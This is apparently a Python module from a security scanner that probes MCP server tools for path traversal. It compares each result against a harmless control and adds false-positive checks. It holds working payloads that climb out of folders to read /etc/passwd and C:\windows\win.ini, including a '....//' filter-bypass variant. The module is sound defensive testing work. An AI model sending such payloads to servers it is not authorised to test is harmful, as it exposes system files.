"""Path traversal through a direct call of an MCP server's own tools (spec 224).

For each path argument ziran sends a harmless value first (the control), then the payloads. The
verdict rests on the content of a system file in the reply, which ziran did not send and the
control did not return. Fixed rules, no model.
"""

from __future__ import annotations

import asyncio
import base64
import re
import secrets
import time
from dataclasses import dataclass, field
from typing import TYPE_CHECKING, Any, Final

from ziran.application.a2a_probe.probes import probe_result
from ziran.application.mcp_direct.safety import description, names_root, refusal, shown, takes_path
from ziran.application.mcp_direct.schema import MAX_TEXT, InputSchema, SchemaError, declared
from ziran.domain.attempt_scope import count_query
from ziran.domain.entities.capability import AgentCapability, CapabilityType
from ziran.domain.entities.target import McpConfig
from ziran.domain.interfaces.mcp_wire import McpReply, McpWire
from ziran.domain.text import bounded_tool_name

if TYPE_CHECKING:
    from collections.abc import AsyncIterator, Awaitable, Callable, Iterable, Iterator

    from ziran.application.mcp_direct.schema import Location
    from ziran.domain.entities.attack import AttackResult, AttackVector

MAX_CALLS: Final = 100
MAX_TOOLS: Final = 500
MAX_SECONDS: Final = 45.0  # below the scan's 60 seconds for one vector, so the rows are kept
_MAX_SILENT: Final = 3
_NAMED: Final = 10  # arguments a report line names


@dataclass(frozen=True)
class _Outside:
    """Data of the server's machine that no tool serves as its own."""

    path: str  # below the root of the file system
    absolute: str
    missing: str  # a path beside it that does not exist
    proof: str
    marks: tuple[re.Pattern[str], ...]

    def in_text(self, text: str) -> bool:
        return all(mark.search(text) for mark in self.marks)


_PASSWD: Final = _Outside(
    "etc/passwd",
    "/etc/passwd",
    "etc/ziran-{nonce}",
    "the root line of /etc/passwd (root:...:0:0:)",
    (re.compile(r"\broot:[^:\s]{0,200}:0:0:[^:\n]{0,200}:[^:\n]{0,200}:"),),
)
_ETC: Final = _Outside(
    "etc",
    "/etc",
    "ziran-{nonce}",
    "a list of /etc that names passwd, group and hosts",
    tuple(re.compile(rf"(?<![\w.-]){name}(?![\w.-])") for name in ("passwd", "group", "hosts")),
)
_WIN_INI: Final = _Outside(
    "windows\\win.ini",
    "C:\\windows\\win.ini",
    "windows\\ziran-{nonce}",
    "the content of C:\\windows\\win.ini",
    (re.compile(r"; for 16-bit app support", re.I), re.compile(r"\[fonts\]", re.I)),
)


@dataclass
class _Caller:
    """Sends the calls one at a time and stops at a limit or when the server gives up."""

    wire: McpWire
    deadline: float
    calls: int = 0
    silent: int = 0
    stopped: str = ""

    async def __call__(self, tool: str, arguments: dict[str, Any]) -> McpReply:
        left = self.deadline - time.monotonic()
        if self.calls >= MAX_CALLS:
            self.stopped = self.stopped or f"the limit of {MAX_CALLS} calls was reached"
        elif left <= self.wire.config.probe_delay:
            self.stopped = self.stopped or f"the limit of {MAX_SECONDS:.0f} seconds was reached"
        if self.stopped:
            return McpReply(error=self.stopped)
        if self.calls:
            await asyncio.sleep(self.wire.config.probe_delay)
            left -= self.wire.config.probe_delay
        self.calls += 1
        count_query()
        reply = await self.wire.call(tool, arguments, min(left, self.wire.config.timeout))
        if reply.result is not None and not reply.result.keys() & {"content", "structuredContent"}:
            reply = McpReply(error="no tool result", answered=True)
        self.silent = 0 if reply.answered else self.silent + 1
        if reply.busy:
            self.stopped = f"the server asked for fewer requests ({reply.error})"
        elif self.silent >= _MAX_SILENT:
            self.stopped = f"{_MAX_SILENT} calls in a row got no answer ({reply.error})"
        return reply


@dataclass
class _Argument:
    """One path argument of one tool."""

    call: Callable[[str, dict[str, Any]], Awaitable[McpReply]]
    tool: AgentCapability
    schema: InputSchema
    at: Location
    option: dict[str, Any]
    controls: list[str] = field(default_factory=list)

    async def send(self, value: str) -> McpReply | None:
        """The reply to *value* in this argument; None when the schema does not allow it."""
        arguments = self.schema.fill(self.at, value)
        return None if arguments is None else await self.call(self.tool.name, arguments)

    async def run(self) -> dict[str, Any]:
        if not any(self.schema.fill(self.at, value) for _, value in _payloads("")):
            return {"outcome": "not_tested", "reason": _no_room(self.option)}
        base = await self._control()
        if isinstance(base, McpReply):
            return _unmeasured(f"the harmless call got no result: {base.error}")
        lost = ""
        for kind, prefix in _payloads(_folder(base or "")):
            reply = await self.send(prefix + kind.path)
            if reply is None:
                continue
            if reply.result is None:
                lost = reply.error
            elif kind.in_text(_text(reply.result)):
                return await self._judge(kind, prefix)
        if lost:
            return _unmeasured(f"a call got no result: {lost}")
        if base is None:
            return _unmeasured("the tool refused every harmless value, so a refusal shows nothing")
        return {"outcome": "resisted", "control": base}

    async def _control(self) -> str | McpReply | None:
        """A harmless value the tool accepts; None when it answers each with an error, and the
        last reply when a call got no result."""
        values = [v for v in declared(self.option) if isinstance(v, str)][:2]
        for value in dict.fromkeys([*values, "README.md", "."]):
            reply = await self.send(value)
            if reply is None:
                continue
            if reply.result is None:
                return reply
            self.controls.append(_text(reply.result))
            if reply.result.get("isError") is not True:
                return value
        return None if self.controls else McpReply(error="its schema allows none that ziran has")

    async def _judge(self, kind: _Outside, prefix: str) -> dict[str, Any]:
        """The payload brought *kind*: is it outside data, and did it cross a boundary?"""
        if any(map(kind.in_text, self.controls)):
            return _unmeasured("a harmless call returns the same data")
        missing = await self.send(prefix + kind.missing.format(nonce=secrets.token_hex(4)))
        if missing is None or not missing.answered:
            return _unmeasured("the check with a file that does not exist got no answer")
        if missing.result is not None and kind.in_text(_text(missing.result)):
            return _unmeasured("the server returns the same data for a file that does not exist")
        direct = await self.send(kind.absolute)
        reason = "it returns the file for its absolute path too, and names no root folder"
        if direct is None:
            boundary = "the schema does not allow the absolute path"
        elif direct.answered and not (direct.result and kind.in_text(_text(direct.result))):
            boundary = "the tool does not return the file for its absolute path"
        elif names_root((self.tool.description or "")[:2000].lower(), description(self.option)):
            boundary = "the description keeps the tool inside a folder"
        else:
            boundary = ""
            if not direct.answered:
                reason = f"the call with the absolute path got no answer: {direct.error}"
        row = {"payload": prefix + kind.path, "returned": kind.proof}
        if boundary:
            return {"outcome": "finding", **row, "boundary": boundary}
        return {"outcome": "review", **row, "reason": reason}


def _payloads(folder: str) -> Iterator[tuple[_Outside, str]]:
    """Each target with the prefix that leaves *folder*, a folder the tool accepts."""
    for start in dict.fromkeys((folder and folder + "/", "")):
        yield _PASSWD, start + "../" * 12
        yield _ETC, start + "../" * 12
        yield _WIN_INI, start.replace("/", "\\") + "..\\" * 12
    yield _PASSWD, "....//" * 12  # a filter that removes "../" once leaves "../"


def _folder(value: str) -> str:
    """The folder of the harmless *value*, so a check of the prefix sees what it expects."""
    head, _, last = value.rstrip("/").rpartition("/")
    folder = head if "." in last else value.rstrip("/")
    return folder if len(folder) <= MAX_TEXT // 2 else ""


def _no_room(schema: dict[str, Any]) -> str:
    for key, reason in (
        ("enum", "its schema lists the allowed values"),
        ("const", "its schema allows one value"),
        ("pattern", "its pattern does not allow a path that leaves the folder"),
        ("format", "its format is not a path"),
        ("maxLength", "its maximum length is too short"),
    ):
        if key in schema:
            return reason
    return "its schema does not allow a path that leaves the folder"


def _unmeasured(reason: str) -> dict[str, Any]:
    return {"outcome": "unmeasured", "reason": reason}


def _text(result: dict[str, Any]) -> str:
    """Every text of a tool result, with a file the server sent as Base64 decoded."""
    found: list[str] = []
    stack: list[tuple[str, Any]] = [("", result)]
    while stack:
        key, value = stack.pop()
        if isinstance(value, dict):
            stack.extend(value.items())
        elif isinstance(value, list):
            stack.extend((key, item) for item in value)
        elif isinstance(value, str):
            found.append(value)
            if key in ("blob", "data"):
                try:
                    found.append(base64.b64decode(value).decode("utf-8", "replace"))
                except ValueError:
                    continue
    return "\n".join(found)


def mcp_wire(adapter: object) -> McpWire | None:
    """The wire of *adapter*'s target, or None when that is no MCP server."""
    wire = getattr(adapter, "mcp_wire", None)
    return wire if isinstance(wire, McpWire) else None


async def run_mcp_probe(attack: AttackVector, wire: McpWire | None) -> AttackResult:
    """Call the tools of the target MCP server and judge the replies."""
    if attack.mcp_probe is None:
        raise ValueError(f"vector {attack.id} has no mcp_probe")
    if wire is None:
        return probe_result(attack, False, {"outcome": "unmeasured", "error": "no MCP target"})
    try:
        return probe_result(attack, *await _run(wire))
    finally:
        await wire.close()


async def _run(wire: McpWire) -> tuple[bool, dict[str, Any]]:
    caller = _Caller(wire, time.monotonic() + MAX_SECONDS)
    tools, gap = await wire.list_tools(MAX_SECONDS / 2)
    rows: list[dict[str, Any]] = []
    if gap or len(tools) > MAX_TOOLS:
        rows.append({"tool": "tools/list", "argument": ""})
        rows[0] |= _unmeasured(gap or f"only the first {MAX_TOOLS} tools were read")
    allowed = (wire.config.mcp or McpConfig()).allow_tools
    for raw in tools[:MAX_TOOLS]:
        rows += [row async for row in _tool_rows(raw, allowed, caller)]
    outcomes = {row["outcome"] for row in rows}
    evidence: dict[str, Any] = {"tools": len(tools), "calls": caller.calls, "arguments": rows}
    if "finding" in outcomes:
        found = [row for row in rows if row["outcome"] == "finding"]
        told = [f"{_label(r)} = {r['payload']!r} returned {r['returned']}" for r in found]
        return True, evidence | {
            "response_snippet": "\n".join(told[:_NAMED]),
            "side_effects": {"tools_invoked": sorted({row["tool"] for row in found})},
        }
    if "review" in outcomes:
        signals = [f"{_label(r)}: {r['reason']}" for r in rows if r["outcome"] == "review"]
        evidence |= {"needs_review": True, "signals": signals[:_NAMED]}
    if outcomes != {"resisted"} and outcomes != {"resisted", "not_tested"}:
        reason = "no tool takes a path to read" if not rows else "an argument has no verdict"
        evidence |= {"outcome": "unmeasured", "error": reason}
    return False, evidence


async def _tool_rows(
    raw: dict[str, Any], allowed: list[str], caller: _Caller
) -> AsyncIterator[dict[str, Any]]:
    """A row for each path argument of the tool *raw*."""
    name, about, annotations = raw.get("name"), raw.get("description"), raw.get("annotations")
    if not isinstance(name, str) or not name:
        return
    schema, shown_name = InputSchema(raw.get("inputSchema")), bounded_tool_name(name)
    try:
        places = [(a, f) for a, f in schema.strings().items() if takes_path(_name(a), f)]
        if not places:
            return
        tool = AgentCapability(
            id=name,
            name=name,
            type=CapabilityType.TOOL,
            description=about if isinstance(about, str) else None,
            parameters=raw["inputSchema"],
            annotations=annotations if isinstance(annotations, dict) else {},
        )
        refused = refusal(tool, allowed)
    except SchemaError as exc:
        yield {"tool": shown_name, "argument": "", "outcome": "not_tested", "reason": str(exc)}
        return
    for at, option in places:
        row = {"tool": shown_name, "argument": bounded_tool_name("/".join(map(str, at)))}
        if refused:
            yield row | {"outcome": "not_tested", "reason": refused}
            continue
        try:
            yield row | await _Argument(caller, tool, schema, at, option).run()
        except SchemaError as exc:
            yield row | {"outcome": "not_tested", "reason": str(exc)}


def _name(at: Location) -> str:
    return next((part for part in reversed(at) if isinstance(part, str)), "")


def _label(row: dict[str, Any]) -> str:
    return shown(f"{row['tool']}/{row['argument']}".rstrip("/"))


def report_notes(results: Iterable[AttackResult]) -> list[str]:
    """A report line for each direct test: what it found, and what it did not test and why."""
    notes = []
    for result in results:
        rows = result.evidence.get("arguments")
        if not isinstance(rows, list) or not isinstance(result.evidence.get("calls"), int):
            continue
        found = [f"{_label(r)} returned {r['returned']}" for r in rows if r["outcome"] == "finding"]
        left = [f"{_label(r)}: {r['reason']}" for r in rows if "reason" in r]
        parts = []
        for title, listed in (("finding", found), ("no verdict", left)):
            if listed:
                more = f"; and {len(listed) - _NAMED} more" if len(listed) > _NAMED else ""
                parts.append(f"{title}: {'; '.join(listed[:_NAMED])}{more}")
        if parts:
            notes.append(f"Direct MCP testing ({result.vector_id}), {', '.join(parts)}")
    return notes
